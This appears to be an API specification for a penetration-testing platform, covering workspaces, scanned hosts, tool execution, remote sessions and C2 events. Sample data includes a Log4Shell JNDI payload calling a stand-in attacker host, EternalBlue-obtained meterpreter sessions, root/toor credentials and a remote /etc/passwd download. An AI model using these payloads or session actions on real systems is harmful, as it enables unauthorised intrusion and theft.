# AEGIS API Specification

## Overview

AEGIS provides both REST and WebSocket APIs for all operations. The REST API is used for CRUD operations and stateless requests, while WebSocket is used for real-time updates and streaming data.

**Base URL:** `https://api.aegis-platform.io/v1` (Cloud) or `http://localhost:3000/api/v1` (Desktop)

**Authentication:** Bearer token (JWT) in `Authorization` header

---

## Authentication

### POST `/auth/login`

Authenticate and receive JWT token.

**Request:**
```json
{
  "email": "operator@company.com",
  "password": "SecurePassword123!",
  "mfaToken": "123456"
}
```

**Response:**
```json
{
  "accessToken": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...",
  "refreshToken": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...",
  "expiresIn": 3600,
  "user": {
    "id": "usr_abc123",
    "email": "operator@company.com",
    "name": "John Operator",
    "role": "operator"
  }
}
```

### POST `/auth/refresh`

Refresh expired access token.

**Request:**
```json
{
  "refreshToken": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."
}
```

### POST `/auth/logout`

Invalidate tokens.

---

## Workspaces

### GET `/workspaces`

List all workspaces for the authenticated user.

**Response:**
```json
{
  "workspaces": [
    {
      "id": "ws_abc123",
      "name": "ClientX Pentest",
      "client": "ClientX Corp",
      "createdAt": "2024-01-15T10:00:00Z",
      "updatedAt": "2024-01-15T15:30:00Z",
      "scope": {
        "included": ["10.10.10.0/24", "clientx.com"],
        "excluded": ["10.10.10.100"]
      },
      "stats": {
        "hosts": 24,
        "vulnerabilities": 15,
        "sessions": 2,
        "compromisedHosts": 3
      }
    }
  ],
  "total": 1,
  "page": 1,
  "perPage": 20
}
```

### POST `/workspaces`

Create a new workspace.

**Request:**
```json
{
  "name": "ClientY Assessment",
  "client": "ClientY Inc",
  "scope": {
    "included": ["192.168.1.0/24"],
    "excluded": []
  },
  "config": {
    "autoScan": true,
    "notifications": true
  }
}
```

**Response:**
```json
{
  "id": "ws_xyz789",
  "name": "ClientY Assessment",
  "createdAt": "2024-01-16T09:00:00Z",
  "...": "..."
}
```

### GET `/workspaces/:id`

Get workspace details.

### PATCH `/workspaces/:id`

Update workspace.

### DELETE `/workspaces/:id`

Delete workspace (with confirmation).

### POST `/workspaces/:id/snapshot`

Create a snapshot of current workspace state.

**Request:**
```json
{
  "name": "After initial compromise",
  "description": "Captured state after first shell obtained"
}
```

**Response:**
```json
{
  "snapshotId": "snap_abc123",
  "timestamp": "2024-01-15T14:30:00Z",
  "size": 45678912
}
```

---

## Hosts

### GET `/workspaces/:workspaceId/hosts`

List all hosts in a workspace.

**Query Parameters:**
- `status`: Filter by status (`discovered`, `scanned`, `compromised`)
- `os`: Filter by OS
- `search`: Search by IP or hostname

**Response:**
```json
{
  "hosts": [
    {
      "id": "host_abc123",
      "ip": "10.10.10.5",
      "hostname": "DC-01.corp.local",
      "mac": "00:0c:29:3f:4a:5b",
      "status": "compromised",
      "type": "domain-controller",
      "os": {
        "name": "Windows Server 2019",
        "version": "10.0.17763",
        "family": "windows"
      },
      "ports": [
        {
          "port": 445,
          "protocol": "tcp",
          "state": "open",
          "service": "microsoft-ds",
          "version": "Microsoft Windows SMB"
        }
      ],
      "vulnerabilities": [
        {
          "id": "vuln_xyz789",
          "cve": "CVE-2021-44228",
          "severity": "critical",
          "status": "exploited"
        }
      ],
      "sessions": [
        {
          "id": "session_mno345",
          "type": "meterpreter",
          "user": "CORP\\Administrator"
        }
      ],
      "discoveredAt": "2024-01-15T10:15:00Z",
      "lastScanned": "2024-01-15T11:30:00Z"
    }
  ],
  "total": 24
}
```

### POST `/workspaces/:workspaceId/hosts`

Manually add a host.

**Request:**
```json
{
  "ip": "10.10.10.99",
  "hostname": "web-server-01",
  "type": "server"
}
```

### GET `/workspaces/:workspaceId/hosts/:id`

Get host details.

### PATCH `/workspaces/:workspaceId/hosts/:id`

Update host information.

### DELETE `/workspaces/:workspaceId/hosts/:id`

Remove host from workspace.

### POST `/workspaces/:workspaceId/hosts/:id/note`

Add a note to a host.

**Request:**
```json
{
  "content": "Attempted exploitation but firewall blocked connection",
  "tags": ["exploitation", "blocked"]
}
```

---

## Vulnerabilities

### GET `/workspaces/:workspaceId/vulnerabilities`

List all vulnerabilities.

**Query Parameters:**
- `severity`: Filter by severity
- `status`: Filter by status (`new`, `investigating`, `exploited`, `false-positive`)
- `hostId`: Filter by host

**Response:**
```json
{
  "vulnerabilities": [
    {
      "id": "vuln_abc123",
      "hostId": "host_xyz789",
      "cve": "CVE-2021-44228",
      "name": "Apache Log4j Remote Code Execution",
      "severity": "critical",
      "cvssScore": 10.0,
      "description": "Apache Log4j2 <=2.14.1 JNDI features used in...",
      "status": "exploited",
      "discoveredBy": "nuclei",
      "discoveredAt": "2024-01-15T11:00:00Z",
      "evidence": {
        "url": "http://10.10.10.5:8080/",
        "request": "GET /api/v1/search?q=${jndi:ldap://attacker.com/a}",
        "response": "..."
      },
      "references": [
        "https://nvd.nist.gov/vuln/detail/CVE-2021-44228",
        "https://logging.apache.org/log4j/2.x/security.html"
      ]
    }
  ],
  "total": 15
}
```

### POST `/workspaces/:workspaceId/vulnerabilities`

Manually add a vulnerability.

### PATCH `/workspaces/:workspaceId/vulnerabilities/:id`

Update vulnerability status.

**Request:**
```json
{
  "status": "false-positive",
  "notes": "Vendor confirmed patch already applied"
}
```

---

## Tools

### GET `/tools`

List all available tools.

**Response:**
```json
{
  "tools": [
    {
      "id": "nmap",
      "name": "Nmap",
      "category": "reconnaissance/network",
      "version": "7.94",
      "installed": true,
      "description": "Network scanner and port enumeration",
      "profiles": [
        {
          "id": "quick-scan",
          "name": "Quick Scan",
          "command": "nmap -F ${TARGET}"
        }
      ],
      "compatibleTargets": ["ip", "hostname", "cidr"]
    }
  ]
}
```

### POST `/tools/:toolId/execute`

Execute a tool.

**Request:**
```json
{
  "workspaceId": "ws_abc123",
  "profileId": "version-detection",
  "target": "10.10.10.5",
  "params": {
    "ports": "1-65535",
    "timing": "4"
  },
  "options": {
    "background": false,
    "parseOutput": true,
    "saveRawOutput": true
  }
}
```

**Response:**
```json
{
  "jobId": "job_abc123",
  "status": "running",
  "startedAt": "2024-01-15T12:00:00Z",
  "command": "nmap -sV -p1-65535 -T4 10.10.10.5",
  "pid": 12345
}
```

### GET `/tools/jobs/:jobId`

Get job status and output.

**Response:**
```json
{
  "id": "job_abc123",
  "toolId": "nmap",
  "status": "completed",
  "startedAt": "2024-01-15T12:00:00Z",
  "completedAt": "2024-01-15T12:05:23Z",
  "duration": 323,
  "exitCode": 0,
  "output": "Starting Nmap 7.94...",
  "parsedData": {
    "hosts": [
      {
        "ip": "10.10.10.5",
        "ports": [...]
      }
    ]
  }
}
```

### POST `/tools/jobs/:jobId/cancel`

Cancel a running job.

---

## Sessions

### GET `/workspaces/:workspaceId/sessions`

List all active sessions.

**Response:**
```json
{
  "sessions": [
    {
      "id": "session_abc123",
      "type": "meterpreter",
      "hostId": "host_xyz789",
      "status": "active",
      "localAddr": "192.168.1.100:4444",
      "remoteAddr": "10.10.10.5:49152",
      "user": "CORP\\Administrator",
      "privileges": "SYSTEM",
      "platform": "windows",
      "arch": "x64",
      "lastSeen": "2024-01-15T12:30:45Z",
      "createdAt": "2024-01-15T11:15:00Z",
      "via": "exploit/windows/smb/ms17_010_eternalblue",
      "bytesIn": 245678,
      "bytesOut": 123456,
      "commandCount": 15
    }
  ]
}
```

### POST `/workspaces/:workspaceId/sessions`

Create a new session (e.g., SSH).

**Request:**
```json
{
  "type": "ssh",
  "hostId": "host_xyz789",
  "credentials": {
    "username": "root",
    "password": "toor"
  }
}
```

### GET `/sessions/:id`

Get session details.

### DELETE `/sessions/:id`

Kill a session.

### POST `/sessions/:id/execute`

Execute a command in a session.

**Request:**
```json
{
  "command": "whoami"
}
```

**Response:**
```json
{
  "commandId": "cmd_abc123",
  "output": "corp\\administrator\n",
  "exitCode": 0,
  "duration": 120
}
```

### POST `/sessions/:id/upload`

Upload a file to the remote host.

**Request:** `multipart/form-data`
- `file`: File to upload
- `remotePath`: Destination path on remote host

### POST `/sessions/:id/download`

Download a file from the remote host.

**Request:**
```json
{
  "remotePath": "/etc/passwd"
}
```

**Response:** File download

---

## Reports

### POST `/workspaces/:workspaceId/reports`

Generate a report.

**Request:**
```json
{
  "template": "cinematic",
  "format": "pdf",
  "options": {
    "includeScreenshots": true,
    "includeTimeline": true,
    "includeRawOutput": false
  },
  "branding": {
    "company": "RedTeam Inc",
    "logo": "data:image/png;base64,..."
  }
}
```

**Response:**
```json
{
  "reportId": "report_abc123",
  "status": "generating",
  "estimatedTime": 30
}
```

### GET `/reports/:id`

Get report status or download.

**Response (if completed):**
```json
{
  "id": "report_abc123",
  "status": "completed",
  "format": "pdf",
  "size": 4567890,
  "downloadUrl": "/reports/report_abc123/download",
  "generatedAt": "2024-01-15T16:00:00Z"
}
```

### GET `/reports/:id/download`

Download the generated report file.

---

## WebSocket API

### Connection

```javascript
const ws = new WebSocket('wss://api.aegis-platform.io/v1/ws');

// Authentication
ws.send(JSON.stringify({
  type: 'auth',
  token: 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...'
}));

// Subscribe to workspace events
ws.send(JSON.stringify({
  type: 'subscribe',
  channel: 'workspace:ws_abc123'
}));
```

### Event Types

#### Host Discovered
```json
{
  "type": "host:discovered",
  "timestamp": "2024-01-15T12:00:00Z",
  "data": {
    "workspaceId": "ws_abc123",
    "host": {
      "id": "host_xyz789",
      "ip": "10.10.10.5",
      "hostname": "server-01"
    }
  }
}
```

#### Vulnerability Found
```json
{
  "type": "vuln:discovered",
  "timestamp": "2024-01-15T12:05:00Z",
  "data": {
    "workspaceId": "ws_abc123",
    "vulnerability": {
      "id": "vuln_abc123",
      "hostId": "host_xyz789",
      "cve": "CVE-2021-44228",
      "severity": "critical"
    }
  }
}
```

#### Host Compromised
```json
{
  "type": "host:compromised",
  "timestamp": "2024-01-15T12:30:00Z",
  "data": {
    "workspaceId": "ws_abc123",
    "hostId": "host_xyz789",
    "sessionId": "session_abc123",
    "via": "exploit/windows/smb/ms17_010_eternalblue"
  }
}
```

#### Session Opened/Closed
```json
{
  "type": "session:opened",
  "timestamp": "2024-01-15T12:30:00Z",
  "data": {
    "workspaceId": "ws_abc123",
    "session": {
      "id": "session_abc123",
      "type": "meterpreter",
      "hostId": "host_xyz789",
      "user": "CORP\\Administrator"
    }
  }
}
```

#### C2 Beacon
```json
{
  "type": "c2:beacon",
  "timestamp": "2024-01-15T12:35:00Z",
  "data": {
    "workspaceId": "ws_abc123",
    "sessionId": "session_abc123",
    "implantId": "poshc2_impl_001"
  }
}
```

#### Scan Progress
```json
{
  "type": "scan:progress",
  "timestamp": "2024-01-15T12:02:30Z",
  "data": {
    "jobId": "job_abc123",
    "toolId": "nmap",
    "progress": 45,
    "hostsScanned": 11,
    "hostsTotal": 24,
    "currentHost": "10.10.10.11"
  }
}
```

#### Alert
```json
{
  "type": "alert:critical",
  "timestamp": "2024-01-15T14:00:00Z",
  "data": {
    "workspaceId": "ws_abc123",
    "severity": "critical",
    "title": "C2 Connection Lost",
    "message": "Implant on host 10.10.10.5 has not checked in for 10 minutes",
    "hostId": "host_xyz789"
  }
}
```

---

## Error Handling

All API errors follow this format:

```json
{
  "error": {
    "code": "WORKSPACE_NOT_FOUND",
    "message": "Workspace with ID ws_invalid not found",
    "status": 404,
    "timestamp": "2024-01-15T12:00:00Z",
    "requestId": "req_abc123"
  }
}
```

### Common Error Codes

| Code | Status | Description |
|------|--------|-------------|
| `UNAUTHORIZED` | 401 | Invalid or missing authentication token |
| `FORBIDDEN` | 403 | Insufficient permissions |
| `NOT_FOUND` | 404 | Resource not found |
| `VALIDATION_ERROR` | 400 | Request validation failed |
| `RATE_LIMIT_EXCEEDED` | 429 | Too many requests |
| `INTERNAL_ERROR` | 500 | Internal server error |
| `TOOL_EXECUTION_FAILED` | 500 | Tool execution error |
| `SESSION_TIMEOUT` | 408 | Session timed out |

---

## Rate Limiting

API requests are rate-limited to prevent abuse:

- **Authentication:** 10 requests per minute
- **Read Operations:** 100 requests per minute
- **Write Operations:** 50 requests per minute
- **Tool Execution:** 20 requests per minute

Rate limit headers:
```
X-RateLimit-Limit: 100
X-RateLimit-Remaining: 85
X-RateLimit-Reset: 1610724000
```

---

## Pagination

List endpoints support pagination:

**Query Parameters:**
- `page`: Page number (default: 1)
- `perPage`: Items per page (default: 20, max: 100)
- `sort`: Sort field (default varies by endpoint)
- `order`: Sort order (`asc` or `desc`)

**Response:**
```json
{
  "data": [...],
  "pagination": {
    "page": 1,
    "perPage": 20,
    "total": 156,
    "totalPages": 8,
    "hasNext": true,
    "hasPrev": false
  }
}
```

---

## Versioning

The API uses URL-based versioning (`/v1/`, `/v2/`, etc.). The current version is `v1`.

**Deprecation Policy:**
- New versions announced 3 months in advance
- Old versions supported for 6 months after new version release
- Deprecation warnings in response headers:
  ```
  X-API-Deprecated: true
  X-API-Deprecation-Date: 2024-06-01
  X-API-Sunset-Date: 2024-12-01
  ```

---

## SDK Support

Official SDKs:
- **JavaScript/TypeScript:** `npm install @aegis/sdk`
- **Python:** `pip install aegis-sdk`
- **Go:** `go get github.com/aegis/aegis-sdk-go`

Example usage:
```typescript
import { AegisClient } from '@aegis/sdk';

const client = new AegisClient({
  apiKey: 'your-api-key',
  baseUrl: 'https://api.aegis-platform.io/v1'
});

// Get workspaces
const workspaces = await client.workspaces.list();

// Execute tool
const job = await client.tools.execute('nmap', {
  workspaceId: 'ws_abc123',
  target: '10.10.10.0/24',
  profile: 'quick-scan'
});

// Subscribe to events
client.events.on('host:discovered', (event) => {
  console.log('New host:', event.data.host.ip);
});
```

---

## Webhooks

Configure webhooks to receive events at your own endpoints:

### POST `/webhooks`

Create a webhook.

**Request:**
```json
{
  "url": "https://your-server.com/webhooks/aegis",
  "events": [
    "host:compromised",
    "vuln:discovered",
    "alert:critical"
  ],
  "secret": "your-webhook-secret"
}
```

### Webhook Payload

```json
{
  "id": "webhook_evt_abc123",
  "type": "host:compromised",
  "timestamp": "2024-01-15T12:30:00Z",
  "data": {
    "workspaceId": "ws_abc123",
    "hostId": "host_xyz789"
  },
  "signature": "sha256=abc123..."
}
```

Verify signature using HMAC-SHA256 with your webhook secret.

---

## Conclusion

The AEGIS API provides comprehensive programmatic access to all platform features. The combination of REST and WebSocket APIs ensures both flexibility and real-time performance. With official SDKs and webhook support, integrating AEGIS into existing security workflows is straightforward.
